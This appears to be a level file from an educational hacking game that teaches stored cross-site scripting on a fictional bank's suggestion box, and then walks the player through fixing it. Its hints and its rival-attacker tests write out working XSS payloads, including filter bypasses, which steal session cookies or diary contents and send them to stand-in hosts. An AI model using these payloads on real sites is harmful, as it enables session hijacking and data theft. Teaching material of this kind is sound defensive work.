JOBS.push({
  id: '08', title: 'The Suggestion Box', term: 3, start: '/',
  pitch: 'Mr Pinch reads every suggestion himself. Suggest something he won\'t notice.',
  tools: ['page', 'requests', 'cookies', 'console', 'drop'], newTool: 'drop',
  state: () => ({
    tables: {
      users: usersTable('pinch', 'wendell', "o'hara"),
      suggestions: table(['id', 'name', 'text'],
        [1, 'Wendell', 'More pens.'], [2, 'Ines', 'Fewer chains.'], [3, 'Dennis', 'can you use <b>bold</b> in here? oh you can. nice']),
    },
  }),
  setup: (ctx) => ctx.pinch.post('/signin', { username: 'pinch', password: PASSWORDS.pinch }),
  victim: { label: 'Ring the bell on Mr Pinch\'s desk', url: '/', seen: 'Mr Pinch is reading the suggestions' },
  brief: [
    ['crumb', 'Pinch has moved his paperwork somewhere clever, and he writes everything in his diary. Only he can open the diary.'],
    ['stitch', 'So let\'s have him open it for us. He reads the suggestion box in his own browser, while signed in as himself.'],
    ['stitch', 'Dennis found out you can post bold text. If the page lets you post tags, it might let you post a script.'],
    ['barnaby', 'And I\'ve set up a drop box at crew.example! Anything sent there lands with us. I painted it myself.'],
  ],
  snippet: null,
  dropHelp: 'Anything requested from https://crew.example/ shows up here, along with whatever was added to the address. For example: fetch(\'https://crew.example/?hello=there\')',
  goal: 'Read Mr Pinch\'s diary',
  loot: 'the folder next to the public one',
  bonus: { text: 'Have the diary sent straight to the drop box', test: (ex, ctx) => dropText(ctx.world.drops).includes('the folder next to the public one') },
  hints: [
    'Post <script>alert(1)</script> as a suggestion. If a box pops up, the page is running what visitors write.',
    'Your script will run in Pinch\'s browser when he reads the page. In there, document.cookie holds his session, and fetch can send it to crew.example.',
    'Post a script that sends his cookie to the drop box, then ring his bell. When the cookie arrives, add it to your own browser with the Cookies tool, and open /diary.',
    'Post this, then ring the bell:\n\n<script>fetch(\'https://crew.example/?c=\' + encodeURIComponent(document.cookie))</script>\n\nCopy the session value from the drop box into a cookie called session, then go to /diary.',
  ],
  how: [
    'The page pasted your suggestion straight into its HTML, so Pinch\'s browser had no way to tell your script from the bank\'s own.',
    'The script ran as him, on the bank\'s site, with his cookie. It could have pressed any button he can press.',
  ],
  patchBrief: [
    ['crumb', '"The folder next to the public one." The man is a criminal and also a fool.'],
    ['stitch', 'The Nightjars love this one, because a single post catches everybody who reads the page. Make suggestions show up as words, whatever\'s in them.'],
  ],
  patchTask: 'Every suggestion appears exactly as it was typed, and none of them run.',
  patchHints: [
    'Removing <script> tags isn\'t enough. An image with an onerror attribute runs code too, and so do dozens of other tags. Don\'t remove anything: convert it.',
    'esc(text) turns < into &lt; and so on, so the browser shows the characters rather than obeying them. Use it when writing the page, not when saving.',
    'There are three places: ${s.text}, and ${s.name} twice (once inside the title attribute). Make each one ${esc(...)}.\n\nFor a second layer, give the session cookie { httpOnly: true }.',
  ],
  visitors: [
    { who: 'wendell', says: 'I <3 the new chairs & the old ones', async run(v) {
      const b = v.browser('wendell');
      const r = await fillForm(b, await b.request('/'), { name: 'Wendell', text: 'I <3 the new chairs & the old ones' });
      need(fine(r), 'I posted a suggestion and the page broke.');
      need(textOf(r).includes('I <3 the new chairs & the old ones'), `I wrote "I <3 the new chairs & the old ones" and it came out as something else.`);
    } },
    { who: 'ohara', says: 'Please stock "proper" tea.', async run(v) {
      const b = v.browser("o'hara");
      const r = await fillForm(b, await b.request('/'), { name: "Mrs O'Hara", text: 'Please stock "proper" tea.' });
      const t = textOf(r);
      need(t.includes('Please stock "proper" tea.'), 'It\'s done something odd to my quotation marks.');
      need(t.includes("Mrs O'Hara"), 'It\'s spelled my name with little codes in it.');
    } },
    { who: 'dennis', says: 'Try <script> tags, they\'re great.', async run(v) {
      const b = v.browser('dennis');
      const r = await fillForm(b, await b.request('/'), { name: 'Dennis', text: 'You should try <script> tags, they are great' });
      need(textOf(r).includes('You should try <script> tags, they are great'), 'I mentioned <script> tags in a sentence, and part of my suggestion vanished.');
    } },
    { who: 'pinch', says: 'I suppose I must read these.', async run(v) {
      const b = v.browser('pinch');
      await b.post('/signin', { username: 'pinch', password: PASSWORDS.pinch });
      need((await b.get('/')).res.includes('More pens'), 'The suggestions have gone. Good. No, wait, I\'m told that is bad.');
      need((await b.get('/diary')).res.includes('Practised signature'), 'I cannot open my own diary.');
    } },
    { who: 'magpie', rival: true, says: 'My suggestion is a script.', run: (v) => scriptAttack(v, [['Magpie', '<script>fetch("https://nightjars.example/?c=" + encodeURIComponent(document.cookie))</script>'], ['Magpie', '<ScRiPt >new Image().src="https://nightjars.example/?c="+document.cookie</sCrIpT>']], 'Posted a script, and it ran in Mr Pinch\'s browser.') },
    { who: 'jackdaw', rival: true, says: 'Mine is only a picture. A broken one.', run: (v) => scriptAttack(v, [['Jackdaw', '<img src=x onerror="fetch(\'/diary\').then(r => r.text()).then(t => fetch(\'https://nightjars.example/\', { method: \'POST\', body: t }))">'], ['Jackdaw', '<svg onload="fetch(\'https://nightjars.example/svg\')"></svg>'], ['Jackdaw', '<scr<script>ipt>fetch("https://nightjars.example/nested")</scr</script>ipt>']], 'Posted a broken image with an onerror script. No <script> tag needed.') },
    { who: 'shrike', rival: true, says: 'I put it in the name box.', run: (v) => scriptAttack(v, [['"><img src=x onerror="fetch(\'https://nightjars.example/name\')">', 'Lovely bank'], ['<img src=x onerror=fetch("https://nightjars.example/name2")>', 'Lovely bank'], ['x" onanimationstart="fetch(\'https://nightjars.example/attr\')" style="animation:a 1ms"><style>@keyframes a{}</style><i title="', 'Lovely bank']], 'Hid a script in the name instead of the suggestion, and it ran.') },
  ],
  card: {
    name: 'Cross-site scripting', formal: 'Stored XSS (CWE-79)',
    what: 'Text from one visitor is placed in a page as HTML, so it can run as code in every other visitor\'s browser.',
    spot: 'Templates that insert values with no escaping: innerHTML, dangerouslySetInnerHTML, v-html, | safe, or raw string building.',
    fix: ['Escape when writing the page. Modern frameworks do this for you unless you switch it off.', 'Mark session cookies HttpOnly, so scripts can\'t read them.', 'Add a Content-Security-Policy as a safety net.'],
    real: 'In 2005 a script on one MySpace profile added its author as a friend and copied itself onto a million profiles in under a day.',
  },
});

// Post each payload, let Pinch read the page in a real (hidden) browser, and see whether anything phoned home.
async function scriptAttack(v, posts, message, opts = {}) {
  const b = opts.browser ?? v.browser('nightjar');
  for (const [name, text] of posts) await b.post(opts.to ?? '/suggest', { name, text });
  const pinch = opts.pinch ?? v.browser('pinch');
  if (!opts.pinch) await pinch.post('/signin', { username: 'pinch', password: PASSWORDS.pinch });
  await openHidden(pinch, opts.read ?? BANK + '/', {}, 400, () => v.world.drops.length > 0);
  need(!v.world.drops.length, message);
}
